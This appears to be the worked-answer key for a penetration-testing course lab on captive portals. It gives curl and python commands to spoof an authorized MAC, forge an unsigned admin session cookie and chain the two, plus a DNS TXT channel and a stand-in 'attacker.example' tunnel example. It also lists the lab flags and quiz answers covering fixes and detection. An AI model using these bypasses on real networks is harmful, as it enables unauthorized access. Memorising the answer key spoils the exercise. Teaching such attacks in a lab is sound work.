# Answers: Attacking Captive Portals

Course: PEN-210 (Wireless Network Attacks) · Module 12 · Level 200 (OSWP)

Worked solutions to `lab/README.md`. Start the stack first:

```bash
cd ../lab && docker compose up -d --build
```

All commands assume the gateway is on `http://localhost:8080` and the walled-garden DNS on
`127.0.0.1:15353`. Output is deterministic, so your results should match these exactly.

**Flags**

| Exercise | Flag |
|----------|------|
| 2 (MAC allowlist) | `OSWP210{mac_allowlist_is_not_authentication}` |
| 3 (session forge) | `OSWP210{unsigned_session_cookies_are_forgeable}` |
| 4 (DNS channel) | `OSWP210{dns_walks_straight_through_the_walled_garden}` |
| 5 (vault chain) | `OSWP210{spoofed_mac_plus_forged_admin_equals_full_bypass}` |

---

## Exercise 1 — Fingerprint the captive portal

A plain GET of the root bounces you to the portal — the HTTP-redirection signature:

```bash
curl -s -i http://localhost:8080/ | head -n 4
```
```
HTTP/1.0 302 Found
Location: /portal
Content-Length: 0
```

The OS captive-portal probe confirms you are unauthorized (an authorized client would get `204`; you
get a redirect, which is exactly what makes a phone pop its "Sign in to network" sheet):

```bash
curl -s -o /dev/null -w '%{http_code} -> %{redirect_url}\n' http://localhost:8080/generate_204
#   302 -> http://localhost:8080/portal
```

Map the walled garden — what answers `200` pre-auth:

```bash
for p in / /portal /terms /status /generate_204 /protected/flag; do
  printf '%s  %s\n' "$(curl -s -o /dev/null -w '%{http_code}' http://localhost:8080$p)" "$p"
done
```
```
302  /
200  /portal
200  /terms
200  /status
302  /generate_204
302  /protected/flag
```

**Answers.** (a) `GET /` returns **`302 Found`** with **`Location: /portal`**. (b) `/generate_204`
returning a **302** (not `204`) means an active captive portal is present **and you are not currently
authorized**. (c) Reachable pre-authentication: **`/portal`, `/terms`, `/status`** (all `200`);
everything else redirects. The gateway identifies you by your **MAC address** (locally, the
`X-Client-MAC` header; with no header you are `de:ad:be:ef:00:01`). The standout in the walled garden
is **`/status`**, used next.

## Exercise 2 — Bypass the MAC allowlist

`/status` is inside the walled garden and leaks the allow-table — the offline stand-in for sniffing
authorized client MACs off the air:

```bash
curl -s http://localhost:8080/status
```
```
{"ssid": "CoffeeNet", "your_mac": "de:ad:be:ef:00:01", "authorized": false, "authorized_macs": ["aa:bb:cc:00:11:22"]}
```

The kiosk `aa:bb:cc:00:11:22` is authorized. Present that MAC as your own and read the protected
resource — no voucher, no login:

```bash
curl -s -H 'X-Client-MAC: aa:bb:cc:00:11:22' http://localhost:8080/protected/flag
#   OSWP210{mac_allowlist_is_not_authentication}
```

Sanity check that cloning the MAC fully authorizes you (the OS probe now returns the real `204`):

```bash
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Client-MAC: aa:bb:cc:00:11:22' http://localhost:8080/generate_204
#   204
```

**Reasoning.** The gateway's only network-access check is "is this MAC in the allow-table?" A MAC is a
public, spoofable identifier, not a secret — so copying an already-authorized client's MAC inherits
its authorization. On real hardware you would read the MAC off the air and set it with
`macchanger -m aa:bb:cc:00:11:22 wlan0` on **your own** adapter.

**Flag:** `OSWP210{mac_allowlist_is_not_authentication}`

## Exercise 3 — Forge a weak session token

Log in once with the provided guest voucher and capture the cookie:

```bash
curl -s -i -X POST -H 'X-Client-MAC: de:ad:be:ef:00:01' \
  --data 'voucher=GUEST-7F3A' http://localhost:8080/portal/login | grep -i set-cookie
#   Set-Cookie: session=eyJtYWMiOiAiZGU6YWQ6YmU6ZWY6MDA6MDEiLCAicm9sZSI6ICJndWVzdCJ9; Path=/
```

Decode it — it is just base64url of JSON, with **no signature**:

```bash
echo 'eyJtYWMiOiAiZGU6YWQ6YmU6ZWY6MDA6MDEiLCAicm9sZSI6ICJndWVzdCJ9' | base64 -d
#   {"mac": "de:ad:be:ef:00:01", "role": "guest"}
```

Because nothing authenticates that the server minted the token, mint your own with `role` set to
`admin`:

```bash
TOKEN=$(python3 -c 'import base64,json; print(base64.urlsafe_b64encode(json.dumps({"mac":"de:ad:be:ef:00:01","role":"admin"}).encode()).decode())')
echo "$TOKEN"
#   eyJtYWMiOiAiZGU6YWQ6YmU6ZWY6MDA6MDEiLCAicm9sZSI6ICJhZG1pbiJ9
curl -s -H "Cookie: session=$TOKEN" http://localhost:8080/protected/admin
#   OSWP210{unsigned_session_cookies_are_forgeable}
```

Without a valid admin cookie the endpoint refuses you:

```bash
curl -s http://localhost:8080/protected/admin
#   admin role required (check your session cookie)
```

**Reasoning.** The token carries the authorization claim (`role`) in client-editable plaintext. A
signed token (HMAC) or an opaque random ID backed by a server-side store would make the forged cookie
fail validation. Note you did **not** need an authorized MAC for this endpoint — it is a separate,
app-layer control from the Exercise 2 network gate.

**Flag:** `OSWP210{unsigned_session_cookies_are_forgeable}`

## Exercise 4 — Walk out through the walled-garden DNS

The gateway answers DNS pre-auth, so UDP is an open channel. Pull the TXT record:

```bash
dig @127.0.0.1 -p 15353 flag.portal.lab TXT +short
#   "OSWP210{dns_walks_straight_through_the_walled_garden}"
```

If `dig` is unavailable, `nslookup` works too:

```bash
nslookup -port=15353 -type=TXT flag.portal.lab 127.0.0.1
```

The resolver is deliberately permissive — any name resolves (A → `10.0.0.1`, the portal), modelling
DNS redirection, and any TXT query returns the flag:

```bash
dig @127.0.0.1 -p 15353 anything.example.com +short
#   10.0.0.1
```

**Reasoning / generalisation.** A TXT answer carries arbitrary bytes **out**, and query labels
(`<base32-payload>.tunnel.attacker.example`) carry arbitrary bytes **in**. Chaining the two is a full
bidirectional tunnel; `iodine` and `dns2tcp` automate exactly that to get routed internet through a
portal that "only" allows DNS. This single TXT lookup is that concept in miniature.

**Flag:** `OSWP210{dns_walks_straight_through_the_walled_garden}`

## Exercise 5 — Open the vault (chain the bypasses)

`/protected/vault` checks both controls. Prove each one blocks you alone, then combine. With only the
spoofed MAC:

```bash
curl -s -H 'X-Client-MAC: aa:bb:cc:00:11:22' http://localhost:8080/protected/vault
#   vault locked - missing: admin session (app gate)
```

With only the forged admin cookie:

```bash
TOKEN=$(python3 -c 'import base64,json; print(base64.urlsafe_b64encode(json.dumps({"mac":"de:ad:be:ef:00:01","role":"admin"}).encode()).decode())')
curl -s -H "Cookie: session=$TOKEN" http://localhost:8080/protected/vault
#   vault locked - missing: authorized MAC (network gate)
```

Combine Exercise 2 (spoofed authorized MAC) and Exercise 3 (forged admin cookie):

```bash
VTOK=$(python3 -c 'import base64,json; print(base64.urlsafe_b64encode(json.dumps({"mac":"aa:bb:cc:00:11:22","role":"admin"}).encode()).decode())')
curl -s -H 'X-Client-MAC: aa:bb:cc:00:11:22' -H "Cookie: session=$VTOK" \
  http://localhost:8080/protected/vault
```
```
OSWP210{spoofed_mac_plus_forged_admin_equals_full_bypass}

Weakest control: authorization is anchored to the MAC address. Bind the session to a
signed/authenticated identity over HTTPS instead and the whole chain fails.
```

**Which single fix breaks the chain?** Anchoring authorization to a **cryptographically authenticated
identity** instead of the MAC. If the session were a signed/opaque token bound to a real authenticated
identity over HTTPS, then (a) cloning a MAC would grant nothing on its own, and (b) the forged cookie
would fail signature validation — so no combination of spoofed MAC and hand-made cookie would open the
vault. (Signing the cookie alone stops Exercise 3 and the chain, but leaves the plain `/protected/flag`
MAC bypass of Exercise 2; the deepest root cause is trusting the MAC as the identity.)

**Flag:** `OSWP210{spoofed_mac_plus_forged_admin_equals_full_bypass}`

## Teardown

```bash
cd ../lab && docker compose down          # or: docker compose down --rmi local
```

---

## Self-check quiz

1. A captive-portal network usually uses **open** Wi-Fi. If the radio link is unencrypted, where does
   the "login restriction" actually live, and why does that move the attack surface up the stack?
2. You browse to an HTTPS site and get a certificate error, but plain HTTP sites redirect to a login
   page. What does the certificate error tell you about the gateway?
3. Name the three classic OS captive-portal detection probes and the exact "no portal" response each
   expects. How does a portal use them to trigger the sign-in UI?
4. Why is a MAC address an *identifier* but not an *authenticator*? Give the two properties that
   disqualify it.
5. In Exercise 2 you never entered a voucher, yet you reached a protected resource. What exactly did
   the gateway check, and how did you satisfy it?
6. The session cookie decoded to `{"mac": "...", "role": "guest"}`. What single property made it
   forgeable, and what would a secure token have done differently?
7. The walled garden "only" allowed DNS. Explain how that alone becomes a bidirectional data channel,
   and name a tool that automates it.
8. `/protected/vault` needed both an authorized MAC and an admin session. Why is requiring two weak
   controls still not secure here?
9. Which single mitigation, applied to this gateway, would defeat the entire Exercise 5 chain, and
   why?
10. Give one network-side detection that would catch the MAC-cloning bypass and one that would catch
    the DNS-tunnel bypass.

### Quiz answers

1. The restriction lives in the **gateway**: a layer-3+ packet filter plus a portal **web
   application** that flips a client from "blocked" to "allowed". Because the link layer is open and
   provides no barrier, the exploitable weaknesses are in **DNS, HTTP and the gateway's authorization
   logic**, not in any (absent) Wi-Fi crypto.
2. The gateway **cannot transparently intercept HTTPS** — doing so would require forging a certificate
   your browser rejects, which is the error you see. Portals therefore rely on an **unencrypted HTTP**
   trigger for capture; so probe with HTTP, not HTTPS.
3. Android: `http://.../generate_204` expecting **HTTP 204, empty body**; Apple:
   `captive.apple.com/hotspot-detect.html` expecting a body of exactly **`Success`**; Windows:
   `msftconnecttest.com/ncsi.txt` expecting **`Microsoft NCSI`**. If the probe gets a **redirect**
   instead, the OS concludes a portal is present and opens the sign-in sheet.
4. A MAC is (a) **public** — it is in the clear in every 802.11 data frame, so anyone sniffing can read
   an authorized client's MAC — and (b) **forgeable** — `macchanger`/`ip link` rewrites it in seconds.
   An authenticator must be secret and bound to the holder; a MAC is neither.
5. The gateway checked only whether your **MAC was in its allow-table**. You read an already-authorized
   MAC (`aa:bb:cc:00:11:22`) from the leaky `/status` endpoint and **presented it as your own**
   (`X-Client-MAC`), inheriting that device's authorization.
6. It was **unsigned** (base64 of plaintext JSON) — nothing proved the server issued it, so you could
   edit `role` to `admin` and re-encode it. A secure token would be **signed (HMAC) or encrypted**, or
   an **opaque random ID** mapped to server-side session state, so tampering fails validation.
7. A **TXT answer** carries arbitrary bytes out and **query labels** carry arbitrary bytes in; encode
   data into subdomain labels and read replies from TXT/other records and you have a full tunnel.
   **`iodine`** (IP-over-DNS) or **`dns2tcp`** automates the encoding, chunking and reassembly.
8. Because **both controls are independently bypassable** (spoofed MAC, forged cookie), requiring both
   just means you perform both bypasses. Two weak checks do not compose into a strong one; the attacker
   satisfies each with the same techniques.
9. Anchor authorization to a **cryptographically authenticated identity instead of the MAC** (e.g.
   802.1X/WPA2-Enterprise or a signed, HTTPS-bound session). Then a cloned MAC grants nothing by
   itself and a hand-made cookie fails validation, so neither half of the chain works — removing the
   shared root cause (trusting a public, spoofable identifier) rather than patching one endpoint.
10. MAC cloning: a **WIDS/MAC-collision alert** (one MAC associating from two radios, or an authorized
    MAC appearing from a new device). DNS tunnel: **DNS anomaly detection** on long/high-entropy query
    names and abnormal TXT volume from pre-auth clients.
